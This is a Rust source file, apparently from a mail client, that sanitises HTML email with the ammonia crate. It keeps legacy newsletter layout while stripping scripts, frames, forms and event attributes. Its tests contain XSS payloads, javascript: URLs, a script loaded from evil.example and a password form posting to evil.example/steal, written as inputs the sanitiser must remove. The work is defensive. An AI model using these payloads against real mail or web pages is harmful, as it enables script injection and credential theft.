//! Bereinigung vor jeder Darstellung (Konzept „Formate“): kein JavaScript, keine Formulare, keine
//! Frames, keine Event-Attribute, keine fremden URL-Schemata. Layout-Attribute alter Newsletter
//! (`bgcolor`, `align`, `cellpadding` …), Inline-CSS und `<style>`-Blöcke bleiben erhalten.
//!
//! `ammonia` arbeitet mit einer Positivliste: Was nicht erlaubt ist, fällt weg. Externe Adressen in
//! `src` oder CSS bleiben stehen – ob sie geladen werden, entscheidet die Bilder-Regel beim Abruf.

use std::collections::HashSet;

use ammonia::{Builder, UrlRelative};

/// Tags zusätzlich zu ammonias Vorgabe (die u. a. Tabellen, Listen, Überschriften, `img`, `a` erlaubt).
const EXTRA_TAGS: &[&str] = &["style", "font", "center", "tfoot", "big"];

/// Tags, deren Inhalt mit entfernt wird (nicht nur das Tag).
const DROP_WITH_CONTENT: &[&str] = &[
    "script", "title", "template", "xml", "object", "embed", "applet", "iframe", "frame",
    "frameset", "noframes", "select", "textarea", "button",
];

/// Attribute, die auf jedem Element erlaubt sind.
const GENERIC_ATTRIBUTES: &[&str] = &[
    "style", "class", "id", "dir", "lang", "title", "align", "valign", "width", "height",
    "bgcolor", "color", "border", "role",
];

const TAG_ATTRIBUTES: &[(&str, &[&str])] = &[
    ("a", &["href", "name"]),
    ("img", &["src", "alt", "hspace", "vspace"]),
    (
        "table",
        &["cellpadding", "cellspacing", "frame", "rules", "summary"],
    ),
    (
        "td",
        &["colspan", "rowspan", "nowrap", "abbr", "headers", "scope"],
    ),
    (
        "th",
        &["colspan", "rowspan", "nowrap", "abbr", "headers", "scope"],
    ),
    ("col", &["span"]),
    ("colgroup", &["span"]),
    ("font", &["face", "size"]),
    ("ol", &["start", "type", "reversed"]),
    ("ul", &["type"]),
    ("li", &["value", "type"]),
    ("style", &["type", "media"]),
];

/// Erlaubte URL-Schemata in `href` und `src`.
const SCHEMES: &[&str] = &["http", "https", "mailto", "tel", "cid", "data"];

fn builder() -> Builder<'static> {
    configured(true)
}

/// `styles`: `<style>`-Blöcke behalten (Leseansicht) oder samt Inhalt entfernen (Fragmente).
fn configured(styles: bool) -> Builder<'static> {
    let mut b = Builder::default();
    b.add_tags(EXTRA_TAGS.iter().filter(|t| styles || **t != "style"));
    if styles {
        b.rm_clean_content_tags(["style"]);
    }
    b.add_clean_content_tags(DROP_WITH_CONTENT)
        .add_generic_attributes(GENERIC_ATTRIBUTES)
        .url_schemes(SCHEMES.iter().copied().collect::<HashSet<_>>())
        .url_relative(UrlRelative::Deny)
        .link_rel(Some("noopener noreferrer"))
        .strip_comments(true);
    for (tag, attributes) in TAG_ATTRIBUTES {
        if styles || *tag != "style" {
            b.add_tag_attributes(tag, attributes.iter().copied());
        }
    }
    b
}

/// Markierung für das frühere `<body>` (siehe [`clean`]).
const BODY_MARK: &str = "<div id=\"franko-body\"";

/// Bereinigt eine HTML-Mail. Das Ergebnis ist ein vollständiges Dokument mit `<body>`.
pub fn clean(html: &str) -> String {
    // ammonia liefert ein Fragment; `<body>` wird dabei aufgelöst. Damit Hintergrund, Ränder und
    // Textfarbe des `<body>` erhalten bleiben, wird es vorher in ein markiertes `<div>`
    // umbenannt; dessen bereinigte Attribute wandern danach zurück auf das echte `<body>`.
    let html = rename_body(html);
    let cleaned = builder().clean(&html).to_string();
    let (attributes, content) = lift_body_attributes(&cleaned);
    format!(
        "<!DOCTYPE html><html><head><meta charset=\"utf-8\"></head><body{attributes}>{content}</body></html>"
    )
}

/// Bereinigt eine HTML-Mail zu einem Fragment – für das Original im Zitat einer Antwort (M16):
/// der Inhalt des `<body>` in einem `<div>` mit dessen bereinigten Attributen, ohne `<html>`,
/// `<head>` und `<body>`.
///
/// Anders als [`clean`] fallen `<style>`-Blöcke samt Inhalt weg: im Zitat würden sie die ganze
/// Mail umgestalten. Inline-Styles bleiben.
pub fn clean_fragment(html: &str) -> String {
    let html = rename_body(html);
    let cleaned = configured(false).clean(&html).to_string();
    let (attributes, content) = lift_body_attributes(&cleaned);
    format!("<div{attributes}>{content}</div>")
}

/// Nimmt die Attribute des markierten `<div>` heraus: (` style="…" bgcolor="…"`, Rest).
fn lift_body_attributes(cleaned: &str) -> (String, String) {
    let Some(start) = cleaned.find(BODY_MARK) else {
        return (String::new(), cleaned.to_owned());
    };
    let after = start + BODY_MARK.len();
    // Ende des Tags: erstes `>` außerhalb von Anführungszeichen (html5ever setzt Werte in `"`).
    let mut quoted = false;
    let mut end = None;
    for (i, c) in cleaned[after..].char_indices() {
        match c {
            '"' => quoted = !quoted,
            '>' if !quoted => {
                end = Some(after + i);
                break;
            }
            _ => {}
        }
    }
    let Some(end) = end else {
        return (String::new(), cleaned.to_owned());
    };
    let attributes = cleaned[after..end].to_owned();
    let content = format!("{}<div>{}", &cleaned[..start], &cleaned[end + 1..]);
    (attributes, content)
}

/// `<body …>` → `<div id="franko-body" …>` und `</body>` → `</div>` (Groß-/Kleinschreibung egal).
fn rename_body(html: &str) -> String {
    let lower = html.to_ascii_lowercase();
    let mut out = String::with_capacity(html.len());
    let mut rest = 0;
    let mut search = 0;
    while let Some(found) = lower[search..].find("body") {
        let at = search + found;
        search = at + 4;
        let follows = lower.as_bytes().get(at + 4).copied();
        if !matches!(follows, Some(b' ' | b'>' | b'\t' | b'\n' | b'\r' | b'/')) {
            continue;
        }
        let (prefix, replacement) = if at >= 2 && &lower[at - 2..at] == "</" {
            (at - 2, "</div")
        } else if at >= 1 && &lower[at - 1..at] == "<" {
            (at - 1, BODY_MARK)
        } else {
            continue;
        };
        out.push_str(&html[rest..prefix]);
        out.push_str(replacement);
        rest = at + 4;
    }
    out.push_str(&html[rest..]);
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn body(html: &str) -> String {
        let cleaned = clean(html);
        let start = cleaned.find("<body>").map_or(0, |i| i + 6);
        let end = cleaned.rfind("</body>").unwrap_or(cleaned.len());
        cleaned[start..end].to_owned()
    }

    #[test]
    fn fragments_keep_tables_and_drop_the_document_frame() {
        let out = clean_fragment(
            "<html><head><style>p{color:red}</style><title>T</title></head>\
             <body style=\"color:#333\" onload=\"x()\"><table><tr><td>A</td><td>B</td></tr>\
             </table><script>alert(1)</script><img src=\"cid:logo@x\"></body></html>",
        );
        assert!(out.starts_with("<div style=\"color:#333\">"), "{out}");
        assert!(out.ends_with("</div>"), "{out}");
        assert!(
            out.contains("<table>") && out.contains("<td>B</td>"),
            "{out}"
        );
        assert!(out.contains("src=\"cid:logo@x\""), "{out}");
        for gone in [
            "<html", "<head", "<body", "<title", "script", "onload", "<style",
        ] {
            assert!(!out.contains(gone), "{gone} in {out}");
        }
    }

    #[test]
    fn scripts_and_their_content_are_removed() {
        for attack in [
            "<script>alert(1)</script><p>Hallo</p>",
            "<SCRIPT type=\"text/javascript\">alert(1)</SCRIPT><p>Hallo</p>",
            "<p>Hallo</p><script src=\"https://evil.example/x.js\"></script>",
            "<svg><script>alert(1)</script></svg><p>Hallo</p>",
            "<noscript><p>Hallo</p></noscript>",
        ] {
            let out = body(attack);
            assert!(
                !out.to_ascii_lowercase().contains("script"),
                "{attack} → {out}"
            );
            assert!(!out.contains("alert"), "{attack} → {out}");
            assert!(out.contains("Hallo"), "{attack} → {out}");
        }
    }

    #[test]
    fn event_attributes_are_removed() {
        for attack in [
            "<body onload=\"alert(1)\"><p>Hallo</p></body>",
            "<img src=\"cid:logo\" onerror=\"alert(1)\">",
            "<p onclick=\"alert(1)\" onmouseover='x()'>Hallo</p>",
            "<a href=\"https://example.org\" onfocus=alert(1) autofocus>Link</a>",
            "<table><tr><td ONLOAD=\"alert(1)\">x</td></tr></table>",
        ] {
            let out = body(attack).to_ascii_lowercase();
            assert!(!out.contains("onload"), "{attack} → {out}");
            assert!(!out.contains("onerror"), "{attack} → {out}");
            assert!(!out.contains("onclick"), "{attack} → {out}");
            assert!(!out.contains("onmouseover"), "{attack} → {out}");
            assert!(!out.contains("onfocus"), "{attack} → {out}");
            assert!(!out.contains("alert"), "{attack} → {out}");
        }
    }

    #[test]
    fn forms_and_frames_are_removed() {
        let out = body(
            "<form action=\"https://evil.example/steal\" method=\"post\">\
             <input name=\"pw\" type=\"password\"><button>Senden</button>\
             <select><option>A</option></select><textarea>t</textarea></form>\
             <iframe src=\"https://evil.example\">Ersatz</iframe>\
             <frameset><frame src=\"https://evil.example\"></frameset>\
             <object data=\"x.swf\"></object><embed src=\"x.swf\"><p>Rest</p>",
        )
        .to_ascii_lowercase();
        for gone in [
            "<form",
            "action=",
            "<input",
            "password",
            "<button",
            "senden",
            "<select",
            "<textarea",
            "<iframe",
            "<frame",
            "<object",
            "<embed",
            "evil.example",
        ] {
            assert!(!out.contains(gone), "{gone} in {out}");
        }
        assert!(out.contains("rest"));
    }

    #[test]
    fn dangerous_urls_are_removed() {
        for attack in [
            "<a href=\"javascript:alert(1)\">x</a>",
            "<a href=\"JaVaScRiPt:alert(1)\">x</a>",
            "<a href=\"vbscript:msgbox(1)\">x</a>",
            "<img src=\"javascript:alert(1)\">",
            "<a href=\"file:///etc/passwd\">x</a>",
            "<a href=\"/relativ\">x</a>",
        ] {
            let out = body(attack).to_ascii_lowercase();
            assert!(!out.contains("script:"), "{attack} → {out}");
            assert!(!out.contains("file:"), "{attack} → {out}");
            assert!(!out.contains("/relativ"), "{attack} → {out}");
        }
        let out = body(
            "<a href=\"https://example.org/a?b=1\">x</a><a href=\"mailto:a@example.org\">m</a>\
             <img src=\"cid:logo@x\"><img src=\"data:image/png;base64,AAAA\">",
        );
        assert!(out.contains("href=\"https://example.org/a?b=1\""), "{out}");
        assert!(out.contains("rel=\"noopener noreferrer\""), "{out}");
        assert!(out.contains("mailto:a@example.org"), "{out}");
        assert!(out.contains("src=\"cid:logo@x\""), "{out}");
        assert!(out.contains("src=\"data:image/png;base64,AAAA\""), "{out}");
    }

    #[test]
    fn meta_refresh_base_and_link_are_removed() {
        let out = clean(
            "<html><head><meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">\
             <base href=\"https://evil.example/\"><link rel=\"stylesheet\" href=\"https://evil.example/a.css\">\
             <title>Titel</title></head><body><p>Hallo</p></body></html>",
        )
        .to_ascii_lowercase();
        assert!(!out.contains("evil.example"), "{out}");
        assert!(!out.contains("titel"), "{out}");
        assert!(out.contains("hallo"));
    }

    #[test]
    fn layout_of_old_newsletters_survives() {
        let out = body(
            "<style>.x { color: red }</style>\
             <body bgcolor=\"#eeeeee\" style=\"margin:0\">\
             <table width=\"600\" align=\"center\" cellpadding=\"8\" cellspacing=\"0\" bgcolor=\"#ffffff\">\
             <tr><td valign=\"top\" class=\"x\"><font face=\"Arial\" color=\"#333333\" size=\"2\">Text</font>\
             <center>Mitte</center></td></tr></table></body>",
        );
        for kept in [
            "<style>.x { color: red }</style>",
            "bgcolor=\"#eeeeee\"",
            "style=\"margin:0\"",
            "width=\"600\"",
            "align=\"center\"",
            "cellpadding=\"8\"",
            "valign=\"top\"",
            "class=\"x\"",
            "face=\"Arial\"",
            "<center>",
        ] {
            assert!(out.contains(kept), "{kept} fehlt in {out}");
        }
    }

    #[test]
    fn body_attributes_move_to_the_real_body() {
        let out = clean(
            "<html><body style=\"margin:0;background:#f2f4f6\" bgcolor=\"#eeeeee\" onload=\"x()\">\
             <p>Hallo</p></body></html>",
        );
        assert!(
            out.contains("<body style=\"margin:0;background:#f2f4f6\" bgcolor=\"#eeeeee\">"),
            "{out}"
        );
        assert!(!out.contains("onload"));
        assert!(!out.contains("franko-body"));
        let plain = clean("<p>Ohne Body</p>");
        assert!(plain.contains("<body><p>Ohne Body</p></body>"), "{plain}");
    }

    #[test]
    fn outlook_conditional_comments_are_dropped() {
        let out = body(
            "<!--[if gte mso 9]><xml><o:OfficeDocumentSettings/></xml><![endif]-->\
             <p class=MsoNormal>Hallo<o:p></o:p></p>",
        );
        assert!(!out.contains("mso"), "{out}");
        assert!(!out.contains("OfficeDocument"), "{out}");
        assert!(out.contains("Hallo"));
    }

    #[test]
    fn body_tag_is_renamed_only_as_a_tag() {
        assert_eq!(
            rename_body("<BODY bgcolor=x><p>somebody</p></Body >"),
            "<div id=\"franko-body\" bgcolor=x><p>somebody</p></div >"
        );
        assert_eq!(
            rename_body("<tbody><tr></tr></tbody>"),
            "<tbody><tr></tr></tbody>"
        );
    }
}
